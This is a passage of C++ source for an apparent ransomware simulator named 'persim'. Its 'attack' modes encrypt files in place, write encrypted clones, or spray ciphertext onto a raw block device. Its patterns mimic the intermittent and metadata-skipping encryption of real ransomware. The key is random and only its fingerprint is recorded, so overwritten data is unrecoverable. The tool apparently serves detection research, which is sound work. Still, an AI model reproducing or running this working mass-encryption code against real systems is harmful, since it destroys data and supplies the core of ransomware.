	  uint64_t lcm = std::lcm<uint64_t>(16, (uint64_t)sec);
	  burstLen = (burstLen / lcm) * lcm;
	} else {
	  burstLen = (burstLen / sec) * sec;
	}
	if (burstLen == 0) continue; // nothing to write after alignment
	if ((startByte % sec) != 0) die("start offset not sector-aligned");
        std::string ctxPath = std::string("device:") + cfg.direct->device.string();
        auto H = derive_ctx_H(run_id, ctxPath, startByte, startByte + burstLen);

        uint8_t ctrIV[16], cbcIV[16], nonce12[12];
        if (kind==CipherKind::AES_CTR) { std::memcpy(ctrIV, H.data(), 12); std::memset(ctrIV+12, 0, 4); }
        else if (kind==CipherKind::AES_CBC) { std::memcpy(cbcIV, H.data(), 16); }
        else { std::memcpy(nonce12, H.data(), 12); }
        std::string ivHex = (kind==CipherKind::AES_CTR) ? hex(ctrIV,16) :
                            (kind==CipherKind::AES_CBC) ? hex(cbcIV,16) : hex(nonce12,12);

        AesCtrCtx aesCtr; AesCbcCtx aesCbc; ChaChaCtx cha;
        if (kind==CipherKind::AES_CTR)      aesCtr.init(key.data(), ctrIV);
        else if (kind==CipherKind::AES_CBC) aesCbc.init(key.data(), cbcIV);
        else                                cha.init(key.data(), nonce12);

        Digest dig; dig.init();
        uint64_t left = burstLen;
        uint64_t burstCursor = 0;
        //std::vector<uint8_t> out(std::min<uint64_t>(cfg.chunk_size, left));
	size_t align = std::max<size_t>(sec, 4096);                 // safe upper bound
	size_t chunk = (cfg.chunk_size / align) * align;            // make chunk multiple of sector
	if (chunk == 0) chunk = align;

	std::unique_ptr<uint8_t, void(*)(void*)> out(static_cast<uint8_t*>(aligned_alloc_direct(align, chunk)), free);
        while (left > 0) {
	    size_t n = (size_t)std::min<uint64_t>(chunk, left);         // n is sector-aligned by construction
	    // process into 'out.get()'
	    if (kind==CipherKind::AES_CTR)      aesCtr.process(out.get(), &sourceConcat[srcOff + burstCursor], n);
	    else if (kind==CipherKind::AES_CBC) aesCbc.process(out.get(), &sourceConcat[srcOff + burstCursor], n);
	    else                                cha.process(out.get(), &sourceConcat[srcOff + burstCursor], n);

	    // direct write
	    off_t device_offset = (off_t)(startByte + burstCursor);
	    pwrite_all_direct(device_pathfd, out.get(), n, device_offset, sec);

            dig.update(out.get(), n);

            // Optional stats
            if (stats && stats->enabled) stats->total_bytes += n;

            if (audit && audit->enabled) {
                json ev;
                ev["type"] = "spray_chunk";
                ev["run_id"] = run_id;
                ev["device"] = cfg.direct->device.string();
                ev["start_block"] = b.start_block;
                ev["cipher"] = cfg.cipher;
                ev["iv_or_nonce_hex"] = ivHex;
                ev["device_offset"] = startByte + burstCursor;
                ev["burst_offset"]  = burstCursor;
                ev["length"] = n;
                ev["ciphertext_sha256"] = "sha256:" + Digest::once(out.get(), n);
                audit->log(ev);
            }

            // Optional: write ciphertext chunk to /dev/null for perf measurement
            if (nullSink && nullSink->enabled) {
                nullSink->write_all(out.get(), n);
            }

            burstCursor += n;
            left -= n;
        }

        json j;
        j["device"] = cfg.direct->device.string();
        j["start_block"] = b.start_block;
        j["len_bytes"] = (uint64_t)burstLen;
        j["iv_or_nonce_hex"] = ivHex;
        j["ciphertext_digest"] = "sha256:" + dig.finalHex();
        manifest["spray"].push_back(std::move(j));

        srcOff += b.len_bytes; // consumed this many source bytes (CBC may shrink burstLen, which is fine)
    }
}

// ---------- main ----------

static Args parse_args(int argc, char** argv) {
    Args a;
    for (int i=1;i<argc;i++) {
        std::string v = argv[i];
        if (v=="--config" && i+1<argc) { a.configPath = argv[++i]; }
        else if (v=="--manifest" && i+1<argc) { a.manifestPath = argv[++i]; }
        else if (v=="--audit" && i+1<argc) { a.auditPath = fs::path(argv[++i]); }
        else if (v=="--null-sink") { a.nullSink = true; }
        else if (v=="--stats") { a.stats = true; }
        else if (v=="--run-id" && i+1<argc) { a.runIdOverride = argv[++i]; }
        else if (v=="--skip-metadata") { a.skipMetadata = true; }
        else if (v=="--start-offset" && i+1<argc) { a.planStartOffset = parse_size_bytes_cli(argv[++i]); }
	else if (v=="-h" || v=="--help") {
	  const char* prog = strrchr(argv[0], '/') ? strrchr(argv[0], '/') + 1 : argv[0];
	  std::cout <<
            "Usage: " << prog << " --config persim.toml [--manifest manifest.json] [--audit audit.ndjson]\n"
            "                      [--skip-metadata] [--start-offset N[KiB|MiB|GiB]]\n"
            "                      [--null-sink] [--stats] [--run-id X]\n"
	    "  --config     TOML config file\n"
	    "  --manifest   Output manifest JSON path (default: manifest.json)\n"
	    "  --audit      Optional Audit NDJSON path (per-chunk writes)\n"
            "  --skip-metadata  Restrict encryption to format-aware data sections (PDF streams, ZIP entry data, etc.)\n"
            "  --start-offset  Skip first N bytes of each file when planning regions (overrides TOML params.start_offset)\n"	    
	    "  --null-sink  Write ciphertext chunks to /dev/null for performance measurement\n"
	    "  --stats      Print total processed bytes, wall time, and MiB/s\n"
	    "  --run-id X   Override auto-generated run_id for deterministic runs\n";
	  std::exit(0);
	}
    }
    if (a.configPath.empty()) die("--config required");
    return a;
}

int main(int argc, char** argv) {
    Args args = parse_args(argc, argv);

    // Optional stats
    Stats stats; stats.enabled = args.stats; if (stats.enabled) stats.t0 = Steady::now();

    Config cfg = load_config(args.configPath);
    if (args.planStartOffset) cfg.plan_start_offset = *args.planStartOffset;
    if (args.skipMetadata)    cfg.skip_metadata     = true;
    
    // Session key (32B) and fingerprint
    if (cfg.key_file) {
        std::ifstream f(*cfg.key_file, std::ios::binary);
        if (!f) die("cannot open key_file");
        std::vector<uint8_t> k(32);
        f.read((char*)k.data(), k.size());
        if (f.gcount()!= (std::streamsize)k.size()) die("key_file must be exactly 32 bytes");
        cfg.key = {0}; std::memcpy(cfg.key.data(), k.data(), 32);
    } else {
        auto k = getrandom_bytes(32);
        cfg.key = {0}; std::memcpy(cfg.key.data(), k.data(), 32);
    }
    {
        auto h = sha256_bytes(std::vector<uint8_t>(cfg.key.begin(), cfg.key.end()));
        cfg.key_fingerprint_hex = "sha256:" + hex(h.data(), h.size());
    }

    // run_id: override if provided, else autogen
    if (args.runIdOverride && !args.runIdOverride->empty()) {
        cfg.run_id = *args.runIdOverride;
    } else {
        cfg.run_id = make_run_id_autogen();
    }
    PRNG prng = make_prng(cfg.run_id);

    // Optional audit & /dev/null sink
    Audit audit;
    if (args.auditPath) audit.open(*args.auditPath);
    NullSink nullSink;
    if (args.nullSink) nullSink.open();

    json manifest;
    manifest["schema"] = "persim-manifest/v1";
    manifest["run_id"] = cfg.run_id;
    manifest["key_fingerprint"] = cfg.key_fingerprint_hex;
    manifest["cipher"] = cfg.cipher;
    manifest["skip_metadata"] = cfg.skip_metadata;
    manifest["attack"] = cfg.attack;
    manifest["pattern"] = cfg.pattern;
    manifest["chunk_size_bytes"] = (uint64_t)cfg.chunk_size;
    manifest["plan_start_offset"] = (uint64_t)cfg.plan_start_offset;
    // optional params (only include those present)
    {
        json params = json::object();
        if (cfg.bytes) params["bytes"] = *cfg.bytes;
        if (cfg.skip) params["skip"] = *cfg.skip;
        if (cfg.frac) params["frac"] = *cfg.frac;
        if (cfg.animagus_frac) params["animagus_frac"] = *cfg.animagus_frac;
        manifest["params"] = params;
    }
    manifest["files"] = json::array();
    manifest["spray"] = json::array();

    // FILE MODES
    if (cfg.attack=="overwrite" || cfg.attack=="clone") {
        auto entries = enumerate_files(cfg.input_root, cfg);

        if (cfg.attack=="clone") {
            if (!cfg.output_root) die("output_root required for clone");
            clone_tree_precopy(cfg, entries);
        }

        cfg.dataset_hash_hex = dataset_hash_listing(entries);
        manifest["dataset_hash"] = "sha256:" + cfg.dataset_hash_hex;

        CipherKind kind = parse_cipher(cfg.cipher);

        for (auto& fe : entries) {	  
            // Intended output path and non-writable path FD
            fs::path outPath = (cfg.attack=="overwrite")
                ? fe.absPath
                : (cfg.output_root.value() / fs::path(fe.relUtf8).parent_path() /
                   fs::path("cloned-" + fs::path(fe.absPath).filename().string()));
            //int outPathFd = open_pathfd_strict(outPath);
	    int inputPathFd = -1;
	    int outPathFd = -1;
	    struct stat stOpen{};

	    if (cfg.attack=="overwrite") {
	      outPathFd = open_for_overwrite_inplace(outPath);
	      inputPathFd = outPathFd;
	    } else if (cfg.attack=="clone") {
	      inputPathFd = open(fe.absPath.c_str(), O_RDONLY | O_CLOEXEC | O_NOFOLLOW);
	      if (inputPathFd<0)
		die("open failed: " + fe.absPath.string());
	      if (fstat(inputPathFd, &stOpen)!=0) {
		die("fstat failed before processing");
	      }
	      outPathFd = open_for_clone_dest(outPath);
	    } else die("attack not valid");

            json jf; jf["path"] = fe.relUtf8;
            jf["out_target"] = outPath.generic_string();
            jf["out_pathfd"] = outPathFd; // FYI only; ephemeral
            jf["regions"] = json::array();

	    // ---- Base plan (ignores metadata) ----
	    std::vector<Region> base;
	    if (cfg.pattern=="full") base = plan_full(fe.size, cfg.plan_start_offset);
	    else if (cfg.pattern=="fast") base = plan_fast(fe.size, *cfg.bytes, cfg.plan_start_offset);
	    else if (cfg.pattern=="skipstep") base = plan_skipstep(fe.size, *cfg.bytes, *cfg.skip, cfg.plan_start_offset);
	    else if (cfg.pattern=="smart") base = plan_smart(fe.size, *cfg.bytes, *cfg.frac, cfg.plan_start_offset);
	    else if (cfg.pattern=="animagus") {
	      std::string label = std::string("animagus|") + fe.relUtf8;
	      base = plan_animagus(fe.size, *cfg.animagus_frac, prng, cfg.run_id, label, cfg.plan_start_offset);
	    } else die("pattern not valid for file modes");

	    // ---- If requested, restrict to data sections (metadata skipping) ----
	    std::vector<Region> regs = base;
	    if (cfg.skip_metadata) {
	      // Build windows using the INPUT fd (plaintext source).
	      // Always intersect; if windows is empty, the result is empty (no writes).
	      std::vector<Region> windows = data_windows_for_file(inputPathFd, fe.size, fe.relUtf8);
	      regs = intersect_regions(base, windows);
	    }

	    // Nothing to do?
	    if (regs.empty()) {
	      // still emit file entry with empty regions
	      manifest["files"].push_back(std::move(jf));
	      if (cfg.attack=="clone") { if (inputPathFd>=0) close(inputPathFd); }
	      continue;
	    }

            for (auto& r : regs) {
                json jr;
                encrypt_region_stream(cfg, fe, r, kind, cfg.key, cfg.run_id,
                                      inputPathFd, outPath.generic_string(), outPathFd,
                                      &audit, &stats, args.nullSink ? &nullSink : nullptr, jr);
                jf["regions"].push_back(std::move(jr));
            }
	    if (fsync(outPathFd) != 0) die("fsync failed");
	    
            close(outPathFd);
	    if (cfg.attack=="clone") {
	      struct stat stClose{};
	      if (fstat(inputPathFd, &stClose)!=0) die("fstat failed after processing");
	      if (stOpen.st_size != stClose.st_size ||
		  stOpen.st_ino  != stClose.st_ino  ||
		  stOpen.st_mtime!= stClose.st_mtime) {
		die("source file changed during processing: " + fe.relUtf8);
	      }
	      close(inputPathFd);
	    }
            manifest["files"].push_back(std::move(jf));
        }
    }

    // DIRECT / SPRAY with device mount check
    if (cfg.attack=="direct") {
        assert_device_unmounted_for_spray(cfg.direct->device);
        //int devPathFd = open_pathfd_strict(cfg.direct->device);
	BlockDevInfo bdi{};
	int devPathFd = open_block_device_for_spray(cfg.direct->device, &bdi);

        auto srcBytes = read_concat_source(cfg);
        auto bursts   = plan_spray_bursts(cfg, bdi.logical_sector, cfg.run_id, prng);
        CipherKind kind = parse_cipher(cfg.cipher);
        simulate_spray_encrypt(cfg, srcBytes, bursts, cfg.run_id, cfg.key, kind, devPathFd, bdi,
                               &audit, &stats, args.nullSink ? &nullSink : nullptr, manifest);
	if (fdatasync(devPathFd) != 0) die("fdatasync failed");
	
        close(devPathFd);
    }

    // Write manifest (non-destructive)
    if (args.manifestPath.has_parent_path())
    fs::create_directories(args.manifestPath.parent_path());
    std::ofstream mo(args.manifestPath);
    mo << manifest.dump(2) << "\n";
    mo.close();

    // Emit runinfo sidecar + print a friendly RUN_TAG
    const std::string run_tag = build_run_tag(cfg);
    write_runinfo_sidecar(args.manifestPath, cfg, run_tag);

    std::cout << "Done. Manifest: " << args.manifestPath;
    if (audit.enabled) std::cout << " | Audit NDJSON: " << args.auditPath->string();
    if (nullSink.enabled) std::cout << " | /dev/null bytes: " << nullSink.bytes;
    std::cout << "\n";
    std::cout << "RUN_TAG: " << run_tag << "\n";
    
    if (stats.enabled) {
        double sec = std::chrono::duration<double>(Steady::now() - stats.t0).count();
        double mib = stats.total_bytes / (1024.0*1024.0);
        double mibs = (sec > 0.0) ? (mib / sec) : 0.0;
        std::cout << "[stats] bytes=" << stats.total_bytes << " (" << mib << " MiB)"
                  << " time=" << sec << " s, throughput=" << mibs << " MiB/s\n";
    }
    return 0;
}
